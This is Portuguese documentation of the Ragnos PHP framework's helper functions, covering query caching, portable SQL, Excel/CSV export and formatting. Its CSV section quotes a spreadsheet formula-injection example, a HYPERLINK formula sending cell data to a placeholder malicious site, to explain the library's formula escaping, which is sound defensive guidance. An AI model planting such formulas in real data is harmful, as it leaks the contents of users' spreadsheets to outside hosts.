# Helpers e utilitários PHP

O Ragnos inclui uma coleção de funções auxiliares (helpers) globais pensadas para agilizar tarefas comuns e melhorar o desempenho da aplicação.

!!! note "Onde estão disponíveis"
    Nos datasets, nas consultas (`RQueryController`) e nos dashboards, e em suas views, elas já estão carregadas, exceto as de Excel e CSV, que são carregadas com `helper()` como mostra cada exemplo. Em qualquer outro controlador, em um comando do `spark` ou em uma biblioteca, carregue-as você antes de usá-las:

    ```php
    helper(['Ragnos\Helpers\utiles_helper', 'Ragnos\Helpers\ragnos_helper']);
    ```

## Gestão de banco de dados e cache

### `getCachedData()`

Esta função executa uma consulta SQL pura e armazena o resultado no sistema de cache do CodeIgniter 4. É ideal para consultas pesadas ou relatórios que não exigem dados em tempo real.

```php
function getCachedData(string $sql, array $params = [], ?string $cacheKey = null, int $ttl = 86400): array
```

#### Parâmetros

| Parâmetro | Tipo | Descrição |
| :---------- | :------- | :---------- |
| `$sql` | `string` | A consulta SQL a executar. |
| `$params` | `array` | (Opcional) Array de valores para os parâmetros vinculados (`?`) na consulta. |
| `$cacheKey` | `string` | (Opcional) Identificador único para o cache. Se é `null`, será gerado um hash automático com base na consulta e nos parâmetros. |
| `$ttl` | `int` | (Opcional) Tempo de vida (Time To Live) em segundos. Por padrão é `86400` (24 horas). |

#### Retorno

Devolve um `array` associativo com os resultados da consulta.

#### Exemplo de uso

```php
// Em um model ou controlador

public function obterMetricas()
{
    $sql = "SELECT
                p.productLine,
                SUM(od.quantityOrdered * od.priceEach) as Total
            FROM products p
            JOIN orderdetails od ON p.productCode = od.productCode
            GROUP BY p.productLine";

    // Guardar o resultado em cache por 1 hora (3600 segundos) com uma chave específica
    return getCachedData($sql, [], 'metricas_dashboard', 3600);
}
```

#### ⚠️ Avisos e considerações

1.  **Dados em tempo real:** Não use esta função para dados críticos que mudam constantemente (ex.: estoque em tempo real com alta concorrência, saldos bancários). As informações servidas podem ter até `$ttl` segundos de idade.
2.  **Invalidação do cache:** Se você usa uma `$cacheKey` personalizada (como `'metricas_dashboard'`), pode limpar manualmente esse cache quando os dados mudarem com `cache()->delete('metricas_dashboard')`. Se deixa que o sistema gere a chave automaticamente, a invalidação manual é mais difícil.
3.  **Ambiente de desenvolvimento:** Lembre-se de que, se você está desenvolvendo e mudando dados, pode continuar vendo os dados antigos até limpar o cache (`php spark cache:clear`).
4.  **Muitos usuários ao mesmo tempo:** Quando a cópia vence, uma única requisição executa a consulta e as demais esperam seu resultado (até 30 segundos). Se alguém salvou no Ragnos enquanto o cálculo era feito, o resultado poderia ser anterior a essa alteração: ele é conservado por 60 segundos no máximo, não por todo o `$ttl`.
5.  **Apague chaves, não todo o cache:** `cache()->clean()` também apaga os contadores de tentativas de senha e o que outros módulos guardarem. Use `cache()->delete('chave')`, ou `cache()->deleteMatching('sql_*')` para as chaves automáticas.

### `releaseSession()`

O PHP atende uma de cada vez as requisições de uma mesma sessão: enquanto um relatório demora 10 segundos, as outras abas desse usuário esperam. Esta função libera a sessão para que elas não esperem.

```php
public function vendasAnuais()
{
    $this->checkLogin();
    releaseSession();          // depois de checkLogin() e antes do que demora

    $linhas = getCachedData($sql, [], 'vendas_anuais', 3600);
    // ...
}
```

Depois de chamá-la, a sessão pode ser lida, mas o que você escrever nela (`session()->set()`, mensagens *flash*) já não é gravado. A grade, o relatório avançado, os dashboards e a exportação para o Excel já a chamam.

### `portableSql()`

Adapta ao banco em uso o SQL escrito à mão. Escreva os nomes camelCase entre crases, como no MySQL; no PostgreSQL elas são trocadas por aspas duplas; no MySQL/MariaDB e no SQLite o SQL fica igual (no SQLite, além disso, o Ragnos acrescenta `CONCAT()` e `CONCAT_WS()` se a versão não as traz). No Oracle segue a regra de nomes do driver (`` `customerName` `` → `"customerName"`, `` `gen_usuarios` `` → `"GEN_USUARIOS"`) e também traduz `LIMIT`, `CONCAT()` de três ou mais partes, `CONCAT_WS()` e os `AS` dos aliases de tabela, e acrescenta `FROM DUAL` a um `SELECT` sem tabela. No Firebird aplica a mesma regra de nomes, traduz `LIMIT`, `CONCAT()`/`CONCAT_WS()` (com `COALESCE` e `||`) e acrescenta `FROM RDB$DATABASE` a um `SELECT` sem tabela. No SQL Server troca as crases por colchetes (`[customerName]`) e traduz `LIMIT` para `OFFSET … FETCH` (acrescentando `ORDER BY (SELECT NULL)` se falta). Não toca nas strings entre aspas simples.

```php
function portableSql(string $sql): string
```

`executeQuery()`, `queryToAssocArray()`, `queryToAssocArrayParams()` e `getCachedData()` já a aplicam sozinhas; use-a quando executar SQL por conta própria:

```php
$sql = 'SELECT `customerName` AS `Cliente` FROM customers WHERE `creditLimit` > ?';
$rows = $this->db->query(portableSql($sql), [50000])->getResultArray();
```

Mais detalhes em [Ragnos com PostgreSQL](postgresql.md), [Ragnos com SQLite](sqlite.md), [Ragnos com Oracle](oracle.md), [Ragnos com Firebird](firebird.md) e [Ragnos com SQL Server](sqlserver.md).

### `queryToAssocArray()`

Executa uma consulta SQL e transforma o resultado diretamente em um array associativo do tipo `[id => valor]`. É extremamente útil para preencher listas suspensas (`<select>`).

```php
function queryToAssocArray(string $sql, string $index_key, string $column_key): array
```

#### Exemplo

```php
// Obter a lista de categorias para um dropdown
$sql = "SELECT id, nome FROM categorias ORDER BY nome ASC";
$opcoes = queryToAssocArray($sql, 'id', 'nome');

// Resultado: [1 => 'Casa', 2 => 'Eletrônicos', ...]
```

---

## Exportação de arquivos (Excel e CSV)

### `arrayToXLSXFile()` / `arrayToExcelFile()`

Converte um array associativo ou uma matriz de dados em um arquivo nativo do Microsoft Excel (`.xlsx`) sem precisar de bibliotecas externas ou dependências do Composer como o PhpSpreadsheet. Gera arquivos compactos com estilos modernos (cabeçalhos em negrito e com cor de fundo, grade com bordas, ajuste automático da largura das colunas, painel superior congelado e filtros automáticos).

```php
function arrayToXLSXFile(
    array $results,
    string $fileName = 'temp.xlsx',
    bool $download = true,
    string $sheetName = 'Sheet1',
    array $options = []
): bool
```

#### Parâmetros

| Parâmetro | Tipo | Descrição |
| :--- | :--- | :--- |
| `$results` | `array` | Array associativo ou matriz com os dados a exportar. Os nomes das chaves do primeiro elemento serão usados como cabeçalhos das colunas. |
| `$fileName` | `string` | Nome do arquivo ou caminho de destino (padrão: `'temp.xlsx'`). Se não inclui `.xlsx`, é acrescentado automaticamente. |
| `$download` | `bool` | Se é `true`, envia os cabeçalhos HTTP para baixar o arquivo diretamente no navegador. Se é `false`, salva-o no disco do servidor. |
| `$sheetName` | `string` | Nome da aba da planilha (padrão: `'Sheet1'`). |
| `$options` | `array` | (Opcional) Opções avançadas de personalização e estilo. |

#### Opções de personalização (`$options`)

| Opção | Tipo | Padrão | Descrição |
| :--- | :--- | :--- | :--- |
| `'header_bg'` | `string` | `'1F4E79'` | Cor de fundo do cabeçalho em formato HEX (ex.: `'107C41'` para o verde do Excel, `'2B579A'` para um azul corporativo). |
| `'header_color'` | `string` | `'FFFFFF'` | Cor do texto do cabeçalho em formato HEX. |
| `'auto_width'` | `bool` | `true` | Calcula e ajusta a largura de cada coluna de acordo com o conteúdo mais longo. |
| `'auto_filter'` | `bool` | `true` | Acrescenta as listas de filtro automático do Excel na linha de cabeçalhos. |
| `'freeze_header'` | `bool` | `true` | Congela a primeira linha para que os cabeçalhos permaneçam visíveis ao rolar. |
| `'custom_widths'` | `array` | `[]` | Larguras personalizadas por letra ou índice de coluna (ex.: `['A' => 25, 'B' => 40]`). |
| `'typed'` | `bool` | `false` | Lê os textos já formatados (`$1,234.50`, `39.06 %`, `15/03/2024`, `40,867`) e os escreve como números e datas com a mesma aparência. É usado por *Exportar selecionados*. |
| `'locale'` | `string` | o de `RagnosConfig` | Com `'typed'`, como são lidos os separadores desses textos. |
| `'font_name'` | `string` | `'Calibri'` | Nome da fonte tipográfica. |
| `'font_size'` | `int` | `11` | Tamanho da fonte tipográfica. |

#### Exemplos de uso

##### 1. Download direto no navegador a partir de um controlador
```php
namespace App\Controllers;

class Vendas extends BaseController
{
    public function exportarExcel()
    {
        helper('Ragnos\Helpers\xlsxfiles_helper');

        $db = \Config\Database::connect();
        $vendas = $db->table('orders')
            ->select('orderNumber as Pedido, orderDate as Data, status as Status, customerNumber as Cliente')
            ->get()
            ->getResultArray();

        // Download direto para o usuário como 'relatorio_pedidos.xlsx'
        arrayToXLSXFile($vendas, 'relatorio_pedidos.xlsx');
    }
}
```

##### 2. Salvar no servidor (para anexar a um e-mail ou a um processo em lote)
```php
helper('Ragnos\Helpers\xlsxfiles_helper');

$dados = [
    ['id' => 101, 'produto' => 'Monitor 4K', 'preco' => 450.00, 'estoque' => 12, 'codigo' => '00123'],
    ['id' => 102, 'produto' => 'Teclado mecânico', 'preco' => 95.50, 'estoque' => 30, 'codigo' => '00456'],
];

$caminho = WRITEPATH . 'uploads/relatorios/estoque_' . date('Ymd_His') . '.xlsx';

// Passar download = false salva o arquivo no caminho indicado
if (arrayToXLSXFile($dados, $caminho, false, 'Estoque')) {
    log_message('info', 'Arquivo gerado com sucesso em: ' . $caminho);
}
```

##### 3. Opções avançadas de estilos e filtros
```php
helper('Ragnos\Helpers\xlsxfiles_helper');

$clientes = [
    ['id' => 1, 'nome' => 'Acme Corp', 'saldo' => 15200.75, 'ativo' => true],
    ['id' => 2, 'nome' => 'Globex Ltd', 'saldo' => -350.00, 'ativo' => false],
];

arrayToXLSXFile($clientes, 'clientes_vip.xlsx', true, 'Clientes VIP', [
    'header_bg'     => '107C41', // Verde no estilo do Excel
    'header_color'  => 'FFFFFF', // Texto branco
    'auto_filter'   => true,     // Listas de filtro automáticas
    'freeze_header' => true,     // Linha de cabeçalho fixa
    'custom_widths' => ['A' => 10, 'B' => 35, 'C' => 18, 'D' => 12]
]);
```

---

### `htmlToXLSXFile()` / `htmlToExcelFile()`

Converte conteúdo HTML (tabelas simples ou relatórios complexos do Ragnos com títulos, filtros ativos, data/hora, grupos de quebra de controle, subtotais e resumo geral) em um arquivo nativo do Microsoft Excel (`.xlsx`) sem precisar de bibliotecas externas ou dependências como o PhpSpreadsheet.

Os números, os valores com símbolo (`$1,234.50`), as porcentagens (`39.06 %`) e as datas (`DD/MM/AAAA` ou `AAAA-MM-DD`, com hora opcional) chegam ao Excel como números e datas, com a mesma aparência. Ficam como texto as colunas com datas que começam pelo mês (`12/25/2024`) e os números com mais de 15 dígitos, que o Excel não guarda completos.

Preserva fielmente a hierarquia visual do relatório, ajusta as larguras das colunas automaticamente para evitar textos cortados e aplica uma paleta de estilos executiva, com cores diferenciadas para cabeçalhos, grupos, subtotais e totais gerais.

```php
function htmlToXLSXFile(
    string $html,
    string $fileName = 'reporte.xlsx',
    bool $download = true,
    string $sheetName = 'Reporte',
    array $options = []
): bool
```

#### Parâmetros

| Parâmetro | Tipo | Descrição |
| :--- | :--- | :--- |
| `$html` | `string` | Conteúdo HTML a converter (pode ser uma tabela `<table>` ou o HTML completo de um relatório `#imprimible`). |
| `$fileName` | `string` | Nome do arquivo ou caminho de destino (padrão: `'reporte.xlsx'`). Se não inclui `.xlsx`, é acrescentado automaticamente. |
| `$download` | `bool` | Se é `true`, envia os cabeçalhos HTTP para download direto no navegador. Se é `false`, salva o arquivo em disco. |
| `$sheetName` | `string` | Nome da aba da planilha (padrão: `'Reporte'`). |
| `$options` | `array` | (Opcional) Opções avançadas de personalização de estilos. |

#### Opções de personalização (`$options`)

| Opção | Tipo | Padrão | Descrição |
| :--- | :--- | :--- | :--- |
| `'header_bg'` | `string` | `'1F4E79'` | Cor HEX de fundo para os cabeçalhos das colunas nas tabelas (azul corporativo por padrão). |
| `'header_color'` | `string` | `'FFFFFF'` | Cor HEX do texto dos cabeçalhos das colunas. |
| `'title_color'` | `string` | `'1F4E79'` | Cor HEX usada no título principal do relatório e nas bordas do resumo geral. |
| `'group_bg'` | `string` | `'E9EEF4'` | Cor HEX de fundo para as linhas de cabeçalho de grupo (quebra de controle). |
| `'subtotal_bg'` | `string` | `'F2F4F7'` | Cor HEX de fundo para as linhas de subtotais. |
| `'grand_bg'` | `string` | `'D9E1F2'` | Cor HEX de fundo para a linha do resumo geral (total geral). |
| `'font_name'` | `string` | `'Calibri'` | Nome da fonte tipográfica. |
| `'font_size'` | `int` | `11` | Tamanho base da fonte. |
| `'auto_width'` | `bool` | `true` | Ajustar automaticamente a largura das colunas de acordo com o conteúdo. |
| `'locale'` | `string` | `RagnosConfig::$locale` | Locale para ler os números da tabela: com `pt_BR` ou `es_ES`, `40.867` é exportado como o número 40867 e `1.234,5` como 1234,5. |

#### Exemplos de uso

##### 1. Exportar diretamente um relatório RSimpleLevelReport
```php
helper('Ragnos\Helpers\xlsxfiles_helper');

$relatorio = new \Ragnos\Controllers\RSimpleLevelReport();
$relatorio->quickSetup('Melhores empregados', $dados, ['employeeNumber', 'Empleado', 'TotalVentasTrimestre'], ['Oficina' => ['label' => 'Escritório']]);

// Gerar o HTML do relatório e convertê-lo em um arquivo .xlsx real
$html = $relatorio->generate();
htmlToXLSXFile($html, 'melhores_empregados.xlsx');
```

##### 2. Exportação nativa a partir da instância de RSimpleLevelReport
O objeto `RSimpleLevelReport` inclui o método direto `exportToXLSX()`:
```php
$relatorio = new \Ragnos\Controllers\RSimpleLevelReport();
$relatorio->quickSetup('Margem por linha', $dados, ['productLine', 'MargenTotal']);

// Download direto no navegador
$relatorio->exportToXLSX('margem_por_linha.xlsx');

// Ou salvar no servidor
$relatorio->exportToXLSX(WRITEPATH . 'relatorios/margem.xlsx', false);
```

##### 3. Download direto por parâmetro GET
Qualquer controlador que use `$relatorio->render()` baixa o `.xlsx` se a URL leva `?export=xlsx`, também se insere o relatório em uma view:
```text
http://localhost/ragnos/public/index.php/tienda/reportes/mejoresempleados?export=xlsx
```
A requisição termina em `render()`: o código que vier depois não é executado no download.


### `buildZipPackage()`

Empacota uma coleção de arquivos ou conteúdos em um arquivo ZIP/XLSX padrão. Usa a extensão nativa `\ZipArchive` se está disponível no PHP; caso contrário, passa de forma transparente para um empacotador ZIP nativo escrito em PHP puro (aproveitando `gzdeflate` da extensão `zlib` incorporada no PHP). Assim, a geração de planilhas `.xlsx` funciona com ou sem a extensão compilada `php-zip`.

```php
function buildZipPackage(string $outputPath, array $entries): bool
```

#### Parâmetros

| Parâmetro | Tipo | Descrição |
| :--- | :--- | :--- |
| `$outputPath` | `string` | Caminho completo do arquivo `.zip` ou `.xlsx` a criar. |
| `$entries` | `array` | Array associativo `['caminho/interno' => ['type' => 'string'\|'file', 'content' => ...]]`. |


### `arrayToCSVFile()`

Converte um array associativo em um arquivo `.csv` padrão compatível com Excel e UTF-8 (com BOM incluído, para compatibilidade com caracteres especiais e acentos).

```php
function arrayToCSVFile(
    array $results,
    $fileName = 'temp.csv',
    $download = true,
    $delimiter = ',',
    $enclosure = '"',
    $escape = '',
    bool $escapeFormulas = true
): bool
```

#### Parâmetros

| Parâmetro | Tipo | Descrição |
| :--- | :--- | :--- |
| `$results` | `array` | Array de dados associativos a exportar. |
| `$fileName` | `string` | Nome do arquivo ou caminho de saída (padrão: `'temp.csv'`). |
| `$download` | `bool` | `true` para baixar no navegador, `false` para salvar no disco do servidor. |
| `$delimiter` | `string` | Caractere delimitador de campos (padrão: `','`). |
| `$enclosure` | `string` | Caractere delimitador de texto (padrão: `'"'`). |
| `$escape` | `string` | Caractere de escape (padrão: nenhum, como no padrão RFC 4180). |
| `$escapeFormulas` | `bool` | `true` (padrão) neutraliza os textos que uma planilha executaria como fórmula. |

#### Exemplo de uso

```php
helper('Ragnos\Helpers\csvfiles_helper');

$produtos = [
    ['id' => 1, 'nome' => 'Notebook Gamer', 'preco' => 1200.00],
    ['id' => 2, 'nome' => 'Mouse USB', 'preco' => 25.50],
];

// Download direto em formato CSV compatível com Excel
arrayToCSVFile($produtos, 'catalogo_produtos.csv');
```

#### Fórmulas escondidas nos dados

Um CSV não distingue um texto de uma fórmula. Se alguém salva `=HYPERLINK("http://site-malicioso/?d="&A2,"Ver")` em um campo de texto, a fórmula é ativada no computador de quem exporta e abre o arquivo. Por isso `arrayToCSVFile()` põe um apóstrofo antes dos textos que começam com `=`, `+`, `-` ou `@`: o Excel os mostra como texto, com o apóstrofo à vista. Os números, valores e telefones com sinal (`-5.20`, `+55 11 91234`) não mudam.

- Se o arquivo será lido por um programa e não por uma pessoa, desative isso com `escapeFormulas: false` para que os textos saiam idênticos.
- Se você monta um CSV por conta própria, use `csvSafeCell($valor)` em cada célula.
- Os arquivos `.xlsx` (`arrayToXLSXFile()`, `htmlToXLSXFile()` e os botões de exportar) não têm esse problema: cada texto é escrito marcado como texto e nunca como fórmula.

---

## Depuração e diagnóstico

### `dbgConsola()`

Envia dados do PHP diretamente ao console do navegador do desenvolvedor. Usa `console.log` por injeção de script. **Só funciona em ambiente de desenvolvimento (`development`).**

```php
function dbgConsola($data, string $label = 'dbgConsola')
```

#### Exemplo

```php
$usuarios = $model->findAll();
dbgConsola($usuarios, 'Lista de usuários');
// Veja o console do Chrome/Firefox (F12)
```

### `dbgDie()`

Interrompe a execução do script e devolve os dados fornecidos em formato JSON. É perfeito para depurar chamadas de API ou AJAX.

```php
function dbgDie($data, int $statusCode = 200): never
```

---

## Formato e UI

### `currency()`

Formata números como moeda com o locale e a moeda de `RagnosConfig` (`$locale` e `$currency`), igual a `moneyFormat()`. Você pode passar outro locale ou outra moeda em cada chamada.

```php
function currency(float|int $number, bool $includeSymbol = true, ?string $locale = null, ?string $currencyCode = null): string
```

#### Exemplo

```php
echo currency(1500.50);                    // "R$ 1.500,50" com pt_BR/BRL; "$1,500.50" com es_MX/USD
echo currency(1500.50, false);             // "1.500,50" ou "1,500.50", sem símbolo
echo currency(1500.50, true, 'es_ES', 'EUR'); // "1500,50 €"
```

### `decimalFormat()` / `percentFormat()`

Formatam números e porcentagens com os separadores do locale de `RagnosConfig` (ou o que você passar). `percentFormat()` recebe a porcentagem já expressa em pontos.

```php
function decimalFormat(float|int|string $num, int $decimals = 2, ?string $locale = null): string
function percentFormat(float|int|string $num, int $decimals = 2, ?string $locale = null): string
```

```php
echo decimalFormat(1234.5);  // "1.234,50" com pt_BR; "1,234.50" com es_MX
echo percentFormat(39.234);  // "39,23 %" com pt_BR; "39.23 %" com es_MX
```

Os relatórios (`RSimpleLevelReport`) aceitam também o formato `'percent'` em `setFieldFormats()`.

### `moneyToNumber()`

Converte em número um valor escrito pelo usuário (`"R$ 1.234,56"`, `"$1,234.56"`, `"1.500"`). Quando o texto é ambíguo porque só tem um tipo de separador, decide com o separador decimal do locale: com `pt_BR` `"1.500"` é 1500 e `"1,5"` é 1,5; com `es_MX` `"1,500"` é 1500 e `"1.5"` é 1,5. O JavaScript (`Ragnos.DOM.moneyToNumber`) segue a mesma regra com `RagnosConfig.locale`.

```php
function moneyToNumber(string $amt, ?string $locale = null): float
```

### `returnAsJSON()`

Padroniza as respostas JSON da sua API ou dos controladores AJAX. Trata automaticamente os cabeçalhos HTTP e a codificação UTF-8.

```php
function returnAsJSON($data, $statusCode = 200)
```

#### Exemplo

```php
if (!$usuario) {
    returnAsJSON(['error' => 'Usuário não encontrado'], 404);
}
returnAsJSON($usuario);
```
